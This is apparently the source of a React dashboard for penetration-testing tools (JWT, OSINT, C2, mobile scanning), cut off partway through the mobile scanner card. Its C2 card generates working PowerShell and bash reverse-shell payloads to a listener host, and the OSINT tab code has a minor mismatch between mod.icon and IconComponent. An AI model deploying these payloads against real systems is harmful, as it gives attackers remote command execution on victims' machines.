/* eslint-disable react-hooks/static-components */
'use client';

/**
 * P0 Critical Security Tools Dashboard
 * 
 * Enterprise-grade dashboard component for 9 P0 critical security tools:
 * 1. JWT/OAuth Tester (port 3085) - Token analysis, OAuth misconfig testing
 * 2. OSINT Framework (port 3086) - Email/domain/social/network reconnaissance  
 * 3. C2 Framework Lite (port 3080) - Payload generation, listener management
 * 4. Mobile Scanner (port 3082) - iOS/Android app security analysis
 * 5. IaC Scanner (port 3087) - Terraform/CloudFormation/K8s security
 * 6. Malware Sandbox (port 3081) - Static/dynamic malware analysis
 * 7. BloodHound Service (port 3083) - AD attack path mapping
 * 8. SIEM Engine (port 3084) - Event correlation, dashboards, alerts
 * 9. PCAP Analyzer (port 3088) - Network packet capture analysis
 * 
 * Features:
 * - Modern dark theme with glass-morphism effects
 * - shadcn/ui components exclusively
 * - Lucide React icons for all tool icons
 * - Responsive grid layout (1 col mobile, 2 col tablet, 3-4 col desktop)
 * - Smooth animations and hover effects
 * - Professional color coding by tool category
 */

import React, { useState, useCallback, useMemo } from 'react';
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Badge } from '@/components/ui/badge';
import { Tabs, TabsContent, TabsList, TabsTrigger } from '@/components/ui/tabs';
import { Input } from '@/components/ui/input';
import { Textarea } from '@/components/ui/textarea';
import { Progress } from '@/components/ui/progress';
import { ScrollArea } from '@/components/ui/scroll-area';
import { Separator } from '@/components/ui/separator';
import {
  Select,
  SelectContent,
  SelectItem,
  SelectTrigger,
  SelectValue,
} from '@/components/ui/select';
import {
  Dialog,
  DialogContent,
  DialogDescription,
  DialogFooter,
  DialogHeader,
  DialogTitle,
} from '@/components/ui/dialog';
import {
  DropdownMenu,
  DropdownMenuContent,
  DropdownMenuItem,
  DropdownMenuSeparator,
  DropdownMenuTrigger,
} from '@/components/ui/dropdown-menu';
import { Switch } from '@/components/ui/switch';
import { Skeleton } from '@/components/ui/skeleton';

// Icons - Security focused (lucide-react)
import {
  Shield, ShieldAlert, ShieldCheck, ShieldOff,
  KeyRound, Key, Lock, Unlock, Eye, EyeOff,
  Search, Globe, Network, Wifi, Radio,
  Bug, Skull, Crosshair, Target, Zap,
  Smartphone, Tablet, Monitor, Cpu, HardDrive,
  FileText, FileWarning, FileSearch, Code, CodeXml,
  Activity, BarChart3, TrendingUp, AlertTriangle,
  AlertCircle, CheckCircle2, XCircle, Clock,
  Play, Square, RefreshCw, Plus, Download,
  Settings, MoreVertical, ChevronDown, ChevronRight,
  Upload, Terminal, Database, Users, UserCheck,
  Fingerprint, ScanLine, Radar, Satellite,
  Package, Container, GitBranch, Braces,
  Flame, RadioTower, Waves, ArrowUpRight,
  Loader2, Sparkles, ExternalLink, Copy,
  Filter, ListFilter, Pause, SkipForward,
  Layers, FolderTree, Route, Webhook,
  Info, Ban, CheckSquare, Bell,
} from 'lucide-react';

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

type ToolStatus = 'online' | 'offline' | 'running' | 'error';
type SeverityLevel = 'critical' | 'high' | 'medium' | 'low' | 'info' | 'none';
type ToolCategory = 'offensive' | 'analysis' | 'scanner' | 'intelligence';

interface ToolConfig {
  id: string;
  name: string;
  shortName: string;
  description: string;
  icon: React.ElementType;
  category: ToolCategory;
  port: number;
  status: ToolStatus;
  color: string;
  gradient: string;
  glowColor: string;
  features: string[];
}

interface ToolResult {
  success: boolean;
  data?: Record<string, unknown>;
  error?: string;
  severity?: SeverityLevel;
  timestamp: Date;
}

interface JWTTokenData {
  header: Record<string, unknown>;
  payload: Record<string, unknown>;
  signature: string;
  isValid: boolean;
  expiresAt?: Date;
}

interface OSINTResult {
  target: string;
  findings: Array<{
    type: string;
    source: string;
    data: string;
    severity: SeverityLevel;
  }>;
}

interface C2Payload {
  type: string;
  listener: string;
  output: string;
  command: string;
}

interface MobileScanFinding {
  id: string;
  title: string;
  severity: SeverityLevel;
  category: string;
  description: string;
  location?: string;
}

interface IaCVulnerability {
  id: string;
  ruleId: string;
  severity: SeverityLevel;
  title: string;
  description: string;
  line?: number;
  file?: string;
  remediation: string;
}

interface MalwareAnalysisReport {
  hash: string;
  fileType: string;
  score: number;
  verdict: string;
  behaviors: string[];
  iocs: Array<{ type: string; value: string }>;
  networkConnections: Array<{ ip: string; port: number; protocol: string }>;
}

interface BloodHoundNode {
  id: string;
  name: string;
  type: string;
  properties: Record<string, unknown>;
  attackPaths: number;
}

interface SIEMEvent {
  id: string;
  timestamp: Date;
  source: string;
  eventType: string;
  severity: SeverityLevel;
  message: string;
  correlated: boolean;
}

interface PCAPPacket {
  id: number;
  timestamp: string;
  srcIp: string;
  dstIp: string;
  srcPort: number;
  dstPort: number;
  protocol: string;
  size: number;
  flags?: string;
  threat?: {
    type: string;
    severity: SeverityLevel;
    description: string;
  };
}

// ============================================================================
// TOOL CONFIGURATIONS
// ============================================================================

const P0_TOOLS: ToolConfig[] = [
  // Intelligence Tools (Purple/Pink)
  {
    id: 'jwt-oauth-tester',
    name: 'JWT/OAuth Tester',
    shortName: 'JWT Tester',
    description: 'Token analysis, validation, and OAuth misconfiguration testing',
    icon: KeyRound,
    category: 'intelligence',
    port: 3085,
    status: 'online',
    color: 'text-purple-400',
    gradient: 'from-purple-500 to-pink-500',
    glowColor: 'shadow-glow-violet',
    features: ['JWT Decode', 'Signature Verify', 'OAuth Config Test', 'Token Expiry', 'Claim Analysis'],
  },
  {
    id: 'osint-framework',
    name: 'OSINT Framework',
    shortName: 'OSINT',
    description: 'Email, domain, social media, and network reconnaissance',
    icon: Radar,
    category: 'intelligence',
    port: 3086,
    status: 'online',
    color: 'text-fuchsia-400',
    gradient: 'from-fuchsia-500 to-pink-500',
    glowColor: 'shadow-glow-violet',
    features: ['Email Lookup', 'Domain Recon', 'Social Search', 'Username Enum', 'Network Intel'],
  },
  
  // Offensive Tools (Red/Orange)
  {
    id: 'c2-framework-lite',
    name: 'C2 Framework Lite',
    shortName: 'C2 Lite',
    description: 'Payload generation, listener management, and beacon control',
    icon: Skull,
    category: 'offensive',
    port: 3080,
    status: 'online',
    color: 'text-red-400',
    gradient: 'from-red-500 to-orange-500',
    glowColor: 'shadow-glow-red',
    features: ['Payload Gen', 'Listeners', 'Beacon Mgmt', 'Session Control', 'Keylogger'],
  },

  // Scanner Tools (Green/Teal)
  {
    id: 'mobile-scanner',
    name: 'Mobile Scanner',
    shortName: 'Mobile',
    description: 'iOS/Android application security analysis and vulnerability scanning',
    icon: Smartphone,
    category: 'scanner',
    port: 3082,
    status: 'online',
    color: 'text-emerald-400',
    gradient: 'from-emerald-500 to-teal-500',
    glowColor: 'shadow-glow-emerald',
    features: ['APK Analysis', 'IPA Scan', 'Static Analysis', 'API Testing', 'Permission Audit'],
  },
  {
    id: 'iac-scanner',
    name: 'IaC Scanner',
    shortName: 'IaC',
    description: 'Terraform, CloudFormation, and Kubernetes security scanning',
    icon: Braces,
    category: 'scanner',
    port: 3087,
    status: 'online',
    color: 'text-teal-400',
    gradient: 'from-teal-500 to-cyan-500',
    glowColor: 'shadow-glow-emerald',
    features: ['Terraform', 'CloudFormation', 'Kubernetes', 'Docker', 'Policy as Code'],
  },
  {
    id: 'malware-sandbox',
    name: 'Malware Sandbox',
    shortName: 'Sandbox',
    description: 'Static and dynamic malware analysis with behavior reporting',
    icon: Bug,
    category: 'scanner',
    port: 3081,
    status: 'running',
    color: 'text-green-400',
    gradient: 'from-green-500 to-emerald-500',
    glowColor: 'shadow-glow-emerald',
    features: ['Static Analysis', 'Dynamic Exec', 'Behavior Log', 'IOC Extract', 'YARA Rules'],
  },

  // Analysis Tools (Blue/Cyan)
  {
    id: 'bloodhound-service',
    name: 'BloodHound Service',
    shortName: 'BloodHound',
    description: 'Active Directory attack path mapping and privilege escalation analysis',
    icon: Users,
    category: 'analysis',
    port: 3083,
    status: 'online',
    color: 'text-blue-400',
    gradient: 'from-blue-500 to-indigo-500',
    glowColor: 'shadow-glow-blue',
    features: ['AD Import', 'Path Finding', 'Node Graph', 'Shortest Path', 'Edge Analysis'],
  },
  {
    id: 'siem-engine',
    name: 'SIEM Engine',
    shortName: 'SIEM',
    description: 'Event correlation, real-time dashboards, and alert management',
    icon: Activity,
    category: 'analysis',
    port: 3084,
    status: 'online',
    color: 'text-cyan-400',
    gradient: 'from-cyan-500 to-blue-500',
    glowColor: 'shadow-glow-blue',
    features: ['Event Stream', 'Correlation', 'Dashboards', 'Alert Rules', 'Timeline'],
  },
  {
    id: 'pcap-analyzer',
    name: 'PCAP Analyzer',
    shortName: 'PCAP',
    description: 'Network packet capture analysis with threat detection',
    icon: Network,
    category: 'analysis',
    port: 3088,
    status: 'online',
    color: 'text-sky-400',
    gradient: 'from-sky-500 to-blue-500',
    glowColor: 'shadow-glow-blue',
    features: ['Packet Parse', 'Protocol Decode', 'Threat Detect', 'Flow Analysis', 'Export'],
  },
];

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

const getSeverityBadgeVariant = (severity: SeverityLevel): string => {
  switch (severity) {
    case 'critical': return 'destructive';
    case 'high': return 'destructive';
    case 'medium': return 'secondary';
    case 'low': return 'outline';
    case 'info': return 'outline';
    default: return 'outline';
  }
};

const getSeverityColor = (severity: SeverityLevel): string => {
  switch (severity) {
    case 'critical': return 'text-red-500 bg-red-500/10 border-red-500/20';
    case 'high': return 'text-orange-500 bg-orange-500/10 border-orange-500/20';
    case 'medium': return 'text-yellow-500 bg-yellow-500/10 border-yellow-500/20';
    case 'low': return 'text-blue-500 bg-blue-500/10 border-blue-500/20';
    case 'info': return 'text-gray-500 bg-gray-500/10 border-gray-500/20';
    default: return 'text-muted-foreground bg-muted border-border';
  }
};

const getStatusIcon = (status: ToolStatus): React.ElementType => {
  switch (status) {
    case 'online': return CheckCircle2;
    case 'running': return Activity;
    case 'error': return XCircle;
    default: return XCircle;
  }
};

const getStatusColor = (status: ToolStatus): string => {
  switch (status) {
    case 'online': return 'text-emerald-400';
    case 'running': return 'text-blue-400 animate-pulse';
    case 'error': return 'text-red-400';
    default: return 'text-gray-500';
  }
};

const formatTimestamp = (date: Date): string => {
  return new Intl.DateTimeFormat('en-US', {
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
  }).format(date);
};

// ============================================================================
// SUB-COMPONENT: STATUS INDICATOR
// ============================================================================

interface StatusIndicatorProps {
  status: ToolStatus;
  showLabel?: boolean;
  size?: 'sm' | 'md';
}

const StatusIndicator: React.FC<StatusIndicatorProps> = ({ 
  status, 
  showLabel = true, 
  size = 'sm' 
}) => {
  const Icon = getStatusIcon(status);
  const colorClass = getStatusColor(status);
  const sizeClass = size === 'sm' ? 'h-2 w-2' : 'h-3 w-3';
  const iconSize = size === 'sm' ? 'h-3 w-3' : 'h-4 w-4';

  return (
    <div className={`flex items-center gap-1.5 ${colorClass}`}>
      <div className={`${sizeClass} rounded-full bg-current`} />
      <Icon className={iconSize} />
      {showLabel && (
        <span className="text-xs font-medium capitalize">{status}</span>
      )}
    </div>
  );
};

// ============================================================================
// SUB-COMPONENT: SEVERITY BADGE
// ============================================================================

interface SeverityBadgeProps {
  severity: SeverityLevel;
  count?: number;
}

const SeverityBadge: React.FC<SeverityBadgeProps> = ({ severity, count }) => {
  const colorClass = getSeverityColor(severity);
  
  return (
    <Badge 
      variant="outline" 
      className={`${colorClass} font-mono text-xs`}
    >
      {count !== undefined && `${count} `}
      {severity.toUpperCase()}
    </Badge>
  );
};

// ============================================================================
// SUB-COMPONENT: TOOL CARD HEADER
// ============================================================================

interface ToolCardHeaderProps {
  tool: ToolConfig;
  onSettings?: () => void;
}

const ToolCardHeader: React.FC<ToolCardHeaderProps> = ({ tool, onSettings }) => {
  const Icon = tool.icon;

  return (
    <CardHeader className="pb-3">
      <div className="flex items-start justify-between">
        <div className="flex items-center gap-3">
          <div className={`p-2.5 rounded-xl bg-gradient-to-br ${tool.gradient} shadow-lg`}>
            <Icon className="h-5 w-5 text-white" />
          </div>
          <div className="flex-1 min-w-0">
            <CardTitle className="text-base font-semibold flex items-center gap-2">
              {tool.shortName}
              <StatusIndicator status={tool.status} showLabel={false} />
            </CardTitle>
            <CardDescription className="text-xs mt-0.5 line-clamp-1">
              {tool.description}
            </CardDescription>
          </div>
        </div>
        <DropdownMenu>
          <DropdownMenuTrigger asChild>
            <Button variant="ghost" size="icon" className="h-8 w-8 shrink-0">
              <MoreVertical className="h-4 w-4" />
            </Button>
          </DropdownMenuTrigger>
          <DropdownMenuContent align="end">
            <DropdownMenuItem onClick={onSettings}>
              <Settings className="h-4 w-4 mr-2" />
              Settings
            </DropdownMenuItem>
            <DropdownMenuItem>
              <ExternalLink className="h-4 w-4 mr-2" />
              Open in New Tab
            </DropdownMenuItem>
            <DropdownMenuSeparator />
            <DropdownMenuItem>
              <RefreshCw className="h-4 w-4 mr-2" />
              Restart Service
            </DropdownMenuItem>
          </DropdownMenuContent>
        </DropdownMenu>
      </div>
      
      {/* Port and Features */}
      <div className="flex items-center gap-2 mt-3 flex-wrap">
        <Badge variant="outline" className="text-xs font-mono">
          :{tool.port}
        </Badge>
        <div className="flex gap-1 flex-wrap">
          {tool.features.slice(0, 3).map((feature) => (
            <Badge key={feature} variant="secondary" className="text-xs opacity-80">
              {feature}
            </Badge>
          ))}
          {tool.features.length > 3 && (
            <Badge variant="secondary" className="text-xs">
              +{tool.features.length - 3}
            </Badge>
          )}
        </div>
      </div>
    </CardHeader>
  );
};

// ============================================================================
// SUB-COMPONENT: LOADING SKELETON
// ============================================================================

const LoadingSkeleton: React.FC = () => (
  <div className="space-y-3 p-4">
    <Skeleton className="h-4 w-3/4" />
    <Skeleton className="h-4 w-1/2" />
    <Skeleton className="h-20 w-full" />
  </div>
);

// ============================================================================
// TOOL CARD 1: JWT/OAuth TESTER
// ============================================================================

interface JWTOAuthTesterCardProps {
  tool: ToolConfig;
}

const JWTOAuthTesterCard: React.FC<JWTOAuthTesterCardProps> = ({ tool }) => {
  const [tokenInput, setTokenInput] = useState('');
  const [isLoading, setIsLoading] = useState(false);
  const [result, setResult] = useState<JWTTokenData | null>(null);
  const [error, setError] = useState<string | null>(null);
  const [showResults, setShowResults] = useState(false);

  const handleAnalyze = useCallback(async () => {
    if (!tokenInput.trim()) return;
    
    setIsLoading(true);
    setError(null);
    
    try {
      // Simulate API call
      await new Promise(resolve => setTimeout(resolve, 1500));
      
      // Mock decode JWT
      try {
        const parts = tokenInput.split('.');
        if (parts.length === 3) {
          const header = JSON.parse(atob(parts[0]));
          const payload = JSON.parse(atob(parts[1]));
          
          setResult({
            header,
            payload,
            signature: parts[2].substring(0, 20) + '...',
            isValid: true,
            expiresAt: payload.exp ? new Date(payload.exp * 1000) : undefined,
          });
          setShowResults(true);
        } else {
          throw new Error('Invalid JWT format');
        }
      } catch {
        setError('Failed to decode token. Please check the format.');
      }
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Analysis failed');
    } finally {
      setIsLoading(false);
    }
  }, [tokenInput]);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Token Input */}
        <div className="space-y-2">
          <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5">
            <Key className="h-3.5 w-3.5" />
            JWT Token / OAuth Response
          </label>
          <Textarea
            placeholder="Paste your JWT token or OAuth response here..."
            value={tokenInput}
            onChange={(e) => setTokenInput(e.target.value)}
            className="min-h-[80px] font-mono text-sm resize-none"
          />
        </div>

        {/* Action Buttons */}
        <div className="flex gap-2">
          <Button 
            onClick={handleAnalyze}
            disabled={!tokenInput.trim() || isLoading}
            className="flex-1 bg-gradient-to-r from-purple-600 to-pink-600 hover:from-purple-700 hover:to-pink-700"
            size="sm"
          >
            {isLoading ? (
              <>
                <Loader2 className="h-4 w-4 mr-2 animate-spin" />
                Analyzing...
              </>
            ) : (
              <>
                <Eye className="h-4 w-4 mr-2" />
                Decode & Analyze
              </>
            )}
          </Button>
          <Button variant="outline" size="sm">
            <Copy className="h-4 w-4" />
          </Button>
        </div>

        {/* Results */}
        {isLoading && <LoadingSkeleton />}
        
        {error && (
          <div className="p-3 rounded-lg bg-red-500/10 border border-red-500/20">
            <p className="text-sm text-red-400 flex items-center gap-2">
              <XCircle className="h-4 w-4" />
              {error}
            </p>
          </div>
        )}

        {showResults && result && (
          <div className="space-y-3 animate-in fade-in slide-in-from-bottom-2 duration-300">
            <Separator />
            
            {/* Token Status */}
            <div className="flex items-center justify-between">
              <span className="text-xs text-muted-foreground">Token Status</span>
              <Badge variant={result.isValid ? 'default' : 'destructive'} className="gap-1">
                {result.isValid ? <CheckCircle2 className="h-3 w-3" /> : <XCircle className="h-3 w-3" />}
                {result.isValid ? 'Valid Format' : 'Invalid'}
              </Badge>
            </div>

            {/* Header */}
            <details className="group">
              <summary className="cursor-pointer text-xs font-medium text-muted-foreground hover:text-foreground transition-colors flex items-center gap-1">
                <ChevronRight className="h-3 w-3 transition-transform group-open:rotate-90" />
                Header (Algorithm & Type)
              </summary>
              <pre className="mt-2 p-2 rounded-md bg-black/30 text-xs font-mono overflow-auto max-h-32">
                {JSON.stringify(result.header, null, 2)}
              </pre>
            </details>

            {/* Payload */}
            <details className="group open">
              <summary className="cursor-pointer text-xs font-medium text-muted-foreground hover:text-foreground transition-colors flex items-center gap-1">
                <ChevronRight className="h-3 w-3 transition-transform group-open:rotate-90" />
                Payload (Claims)
              </summary>
              <pre className="mt-2 p-2 rounded-md bg-black/30 text-xs font-mono overflow-auto max-h-40">
                {JSON.stringify(result.payload, null, 2)}
              </pre>
            </details>

            {/* Expiry */}
            {result.expiresAt && (
              <div className="flex items-center justify-between text-xs">
                <span className="text-muted-foreground">Expires</span>
                <span className={result.expiresAt > new Date() ? 'text-emerald-400' : 'text-red-400'}>
                  {result.expiresAt.toLocaleString()}
                </span>
              </div>
            )}

            {/* Severity */}
            <div className="pt-2">
              <SeverityBadge severity={result.payload.role === 'admin' ? 'high' : 'low'} />
            </div>
          </div>
        )}
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 2: OSINT FRAMEWORK
// ============================================================================

interface OSINTFrameworkCardProps {
  tool: ToolConfig;
}

const OSINTFrameworkCard: React.FC<OSINTFrameworkCardProps> = ({ tool }) => {
  const [target, setTarget] = useState('');
  const [activeModule, setActiveModule] = useState('email');
  const [isLoading, setIsLoading] = useState(false);
  const [results, setResults] = useState<OSINTResult | null>(null);

  const modules = [
    { id: 'email', label: 'Email', IconComponent: Globe },
    { id: 'domain', label: 'Domain', IconComponent: Globe2 },
    { id: 'username', label: 'Username', IconComponent: UserCheck },
    { id: 'ip', label: 'IP Address', IconComponent: Wifi },
  ];

  const handleRecon = useCallback(async () => {
    if (!target.trim()) return;
    
    setIsLoading(true);
    
    try {
      await new Promise(resolve => setTimeout(resolve, 2000));
      
      setResults({
        target,
        findings: [
          { type: 'Email Pattern', source: 'Hunter.io', data: `${target}@company.com`, severity: 'info' },
          { type: 'LinkedIn', source: 'LinkedIn', data: `Profile found for ${target}`, severity: 'low' },
          { type: 'Data Breach', source: 'HaveIBeenPwned', data: 'Found in 2 breaches', severity: 'high' },
          { type: 'Social Media', source: 'Twitter', data: `@${target.toLowerCase()}`, severity: 'info' },
        ],
      });
    } catch (err) {
      console.error(err);
    } finally {
      setIsLoading(false);
    }
  }, [target]);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Module Selection */}
        <Tabs value={activeModule} onValueChange={setActiveModule}>
          <TabsList className="grid grid-cols-4 h-8">
            {modules.map((mod) => (
              <TabsTrigger key={mod.id} value={mod.id} className="text-xs">
                <mod.icon />
                <span className="hidden sm:inline ml-1">{mod.label}</span>
              </TabsTrigger>
            ))}
          </TabsList>
        </Tabs>

        {/* Target Input */}
        <div className="space-y-2">
          <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5">
            <Target className="h-3.5 w-3.5" />
            Target ({activeModule})
          </label>
          <Input
            placeholder={
              activeModule === 'email' ? 'user@domain.com' :
              activeModule === 'domain' ? 'example.com' :
              activeModule === 'username' ? 'username' :
              '192.168.1.1'
            }
            value={target}
            onChange={(e) => setTarget(e.target.value)}
            className="font-mono text-sm"
          />
        </div>

        {/* Action Button */}
        <Button 
          onClick={handleRecon}
          disabled={!target.trim() || isLoading}
          className="w-full bg-gradient-to-r from-fuchsia-600 to-pink-600 hover:from-fuchsia-700 hover:to-pink-700"
          size="sm"
        >
          {isLoading ? (
            <>
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
              Running Recon...
            </>
          ) : (
            <>
              <Radar className="h-4 w-4 mr-2" />
              Start Reconnaissance
            </>
          )}
        </Button>

        {/* Results */}
        {isLoading && <LoadingSkeleton />}
        
        {results && (
          <ScrollArea className="max-h-[200px]">
            <div className="space-y-2 pt-2 animate-in fade-in duration-300">
              <Separator />
              <p className="text-xs text-muted-foreground mb-2">
                Found {results.findings.length} results for <strong>{results.target}</strong>
              </p>
              {results.findings.map((finding, idx) => (
                <div 
                  key={idx}
                  className="p-2.5 rounded-lg bg-black/30 border border-white/5 hover:border-white/10 transition-colors"
                >
                  <div className="flex items-start justify-between gap-2">
                    <div className="min-w-0 flex-1">
                      <p className="text-sm font-medium truncate">{finding.type}</p>
                      <p className="text-xs text-muted-foreground mt-0.5">{finding.data}</p>
                    </div>
                    <SeverityBadge severity={finding.severity} />
                  </div>
                  <p className="text-xs text-muted-foreground mt-1">Source: {finding.source}</p>
                </div>
              ))}
            </div>
          </ScrollArea>
        )}
      </CardContent>
    </Card>
  );
};

// Add missing imports for OSINT
const Globe2 = ({ className }: { className?: string }) => (
  <svg className={className} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
    <circle cx="12" cy="12" r="10"/>
    <path d="M12 2a14.5 14.5 0 0 0 0 20 14.5 14.5 0 0 0 0-20"/>
    <path d="M2 12h20"/>
  </svg>
);

// ============================================================================
// TOOL CARD 3: C2 FRAMEWORK LITE
// ============================================================================

interface C2FrameworkCardProps {
  tool: ToolConfig;
}

const C2FrameworkCard: React.FC<C2FrameworkCardProps> = ({ tool }) => {
  const [payloadType, setPayloadType] = useState('powershell');
  const [listenerHost, setListenerHost] = useState('10.0.0.1');
  const [listenerPort, setListenerPort] = useState('4444');
  const [isGenerating, setIsGenerating] = useState(false);
  const [payload, setPayload] = useState<string | null>(null);
  const [listeners, setListeners] = useState([
    { id: 1, name: 'HTTP Listener', host: '10.0.0.1', port: 8080, status: 'active', beacons: 3 },
    { id: 2, name: 'HTTPS Listener', host: '10.0.0.1', port: 8443, status: 'active', beacons: 1 },
  ]);

  const handleGenerate = useCallback(async () => {
    setIsGenerating(true);
    
    try {
      await new Promise(resolve => setTimeout(resolve, 1500));
      
      setPayload(`# Generated ${payloadType} payload
# Listener: ${listenerHost}:${listenerPort}

${payloadType === 'powershell' ? `$client = New-Object System.Net.Sockets.TCPClient('${listenerHost}',${listenerPort});
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
$sendback = (iex $data 2>&1 | Out-String );
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};
$client.Close()` : `#!/bin/bash
bash -i >& /dev/tcp/${listenerHost}/${listenerPort} 0>&1`}`);
    } catch (err) {
      console.error(err);
    } finally {
      setIsGenerating(false);
    }
  }, [payloadType, listenerHost, listenerPort]);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden border-red-500/20">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Payload Type Selection */}
        <div className="grid grid-cols-2 gap-2">
          <Select value={payloadType} onValueChange={setPayloadType}>
            <SelectTrigger className="h-8 text-xs">
              <SelectValue placeholder="Payload Type" />
            </SelectTrigger>
            <SelectContent>
              <SelectItem value="powershell">PowerShell</SelectItem>
              <SelectItem value="bash">Bash</SelectItem>
              <SelectItem value="python">Python</SelectItem>
              <SelectItem value="exe">Windows EXE</SelectItem>
              <SelectItem value="dll">DLL</SelectItem>
              <SelectItem value="macro">Office Macro</SelectItem>
            </SelectContent>
          </Select>
          
          <Select defaultValue="reverse">
            <SelectTrigger className="h-8 text-xs">
              <SelectValue placeholder="Connection Type" />
            </SelectTrigger>
            <SelectContent>
              <SelectItem value="reverse">Reverse Shell</SelectItem>
              <SelectItem value="bind">Bind Shell</SelectItem>
            </SelectContent>
          </Select>
        </div>

        {/* Listener Configuration */}
        <div className="grid grid-cols-2 gap-2">
          <div className="space-y-1">
            <label className="text-xs text-muted-foreground">LHOST</label>
            <Input
              placeholder="10.0.0.1"
              value={listenerHost}
              onChange={(e) => setListenerHost(e.target.value)}
              className="h-8 font-mono text-sm"
            />
          </div>
          <div className="space-y-1">
            <label className="text-xs text-muted-foreground">LPORT</label>
            <Input
              placeholder="4444"
              value={listenerPort}
              onChange={(e) => setListenerPort(e.target.value)}
              className="h-8 font-mono text-sm"
            />
          </div>
        </div>

        {/* Generate Button */}
        <Button 
          onClick={handleGenerate}
          disabled={isGenerating}
          className="w-full bg-gradient-to-r from-red-600 to-orange-600 hover:from-red-700 hover:to-orange-700"
          size="sm"
        >
          {isGenerating ? (
            <>
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
              Generating...
            </>
          ) : (
            <>
              <Skull className="h-4 w-4 mr-2" />
              Generate Payload
            </>
          )}
        </Button>

        {/* Generated Payload */}
        {payload && (
          <div className="animate-in fade-in slide-in-from-top-2 duration-300">
            <Separator />
            <div className="space-y-2 mt-3">
              <div className="flex items-center justify-between">
                <label className="text-xs font-medium text-muted-foreground">Generated Payload</label>
                <Button variant="ghost" size="sm" className="h-6 text-xs">
                  <Copy className="h-3 w-3 mr-1" />
                  Copy
                </Button>
              </div>
              <pre className="p-3 rounded-lg bg-black/50 text-xs font-mono overflow-auto max-h-32 text-green-400 border border-green-500/20">
                {payload}
              </pre>
            </div>
          </div>
        )}

        {/* Active Listeners */}
        <div className="space-y-2">
          <Separator />
          <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5">
            <RadioTower className="h-3.5 w-3.5" />
            Active Listeners ({listeners.reduce((acc, l) => acc + l.beacons, 0)} beacons)
          </label>
          <div className="space-y-1.5">
            {listeners.map((listener) => (
              <div key={listener.id} className="flex items-center justify-between p-2 rounded-md bg-black/30 text-xs">
                <div className="flex items-center gap-2">
                  <div className={`h-2 w-2 rounded-full ${listener.status === 'active' ? 'bg-emerald-400 animate-pulse' : 'bg-gray-500'}`} />
                  <span className="font-medium">{listener.name}</span>
                  <span className="text-muted-foreground font-mono">{listener.host}:{listener.port}</span>
                </div>
                <Badge variant="secondary" className="text-xs">
                  {listener.beacons} beacon{listener.beacons !== 1 ? 's' : ''}
                </Badge>
              </div>
            ))}
          </div>
        </div>
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 4: MOBILE SCANNER
// ============================================================================

interface MobileScannerCardProps {
  tool: ToolConfig;
}

const MobileScannerCard: React.FC<MobileScannerCardProps> = ({ tool }) => {
  const [selectedPlatform, setSelectedPlatform] = useState<'android' | 'ios'>('android');
  const [isScanning, setIsScanning] = useState(false);
  const [scanProgress, setScanProgress] = useState(0);
  const [findings, setFindings] = useState<MobileScanFinding[]>([]);
  const [dragOver, setDragOver] = useState(false);

  const mockFindings: MobileScanFinding[] = [
    { id: '1', title: 'Insecure Data Storage', severity: 'high', category: 'Data Protection', description: 'App stores sensitive data in plain text SharedPreferences' },
    { id: '2', title: 'Weak Cryptographic Implementation', severity: 'critical', category: 'Cryptography', description: 'Uses hardcoded encryption keys in source code' },
    { id: '3', title: 'Insecure Communication', severity: 'medium', category: 'Network Security', description: 'API calls allow cleartext traffic' },
    { id: '4', title: 'Excessive Permissions', severity: 'low', category: 'Permissions', description: 'Requests unnecessary permissions (CAMERA, CONTACTS)' },
  ];

  const handleScan = useCallback(async () => {
    setIsScanning(true);
    setScanProgress(0);
    setFindings([]);

    // Simulate progress
    const interval = setInterval(() => {
      setScanProgress(prev => {
        if (prev >= 100) {
          clearInterval(interval);
          setIsScanning(false);
          setFindings(mockFindings);
          return 100;
        }
        return prev + Math.random() * 15;
      });
    }, 300);
  }, []);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Platform Toggle */}
        <div className="flex gap-2 p-1 rounded-lg bg-black/30">
          <button
            onClick={() => setSelectedPlatform('android')}
            className={`flex-1 flex items-center justify-center gap-2 py-1.5 rounded-md text-xs font-medium transition-colors ${
              selectedPlatform === 'android' 
                ? 'bg-emerald-500/20 text-emerald-400' 
                : 'text-muted-foreground hover:text-foreground'
            }`}
          >
            <Smartphone className="h-3.5 w-3.5" />
            Android (APK)
          </button>
          <button
            onClick={() => setSelectedPlatform('ios')}
            className={`flex-1 flex items-center justify-center gap-2 py-1.5 rounded-md text-xs font-medium transition-colors ${
              selectedPlatform === 'ios' 
                ? 'bg-blue-500/20 text-blue-400' 
                : 'text-muted-foreground hover:text-foreground'
            }`}
          >
            <Tablet className="h-3.5 w-3.5" />
            iOS (IPA)
          </button>
        </div>

        {/* Upload Area */}
        <div
          onDragOver={(e) => { e.preventDefault(); setDragOver(true); }}
          onDragLeave={() => setDragOver(false)}
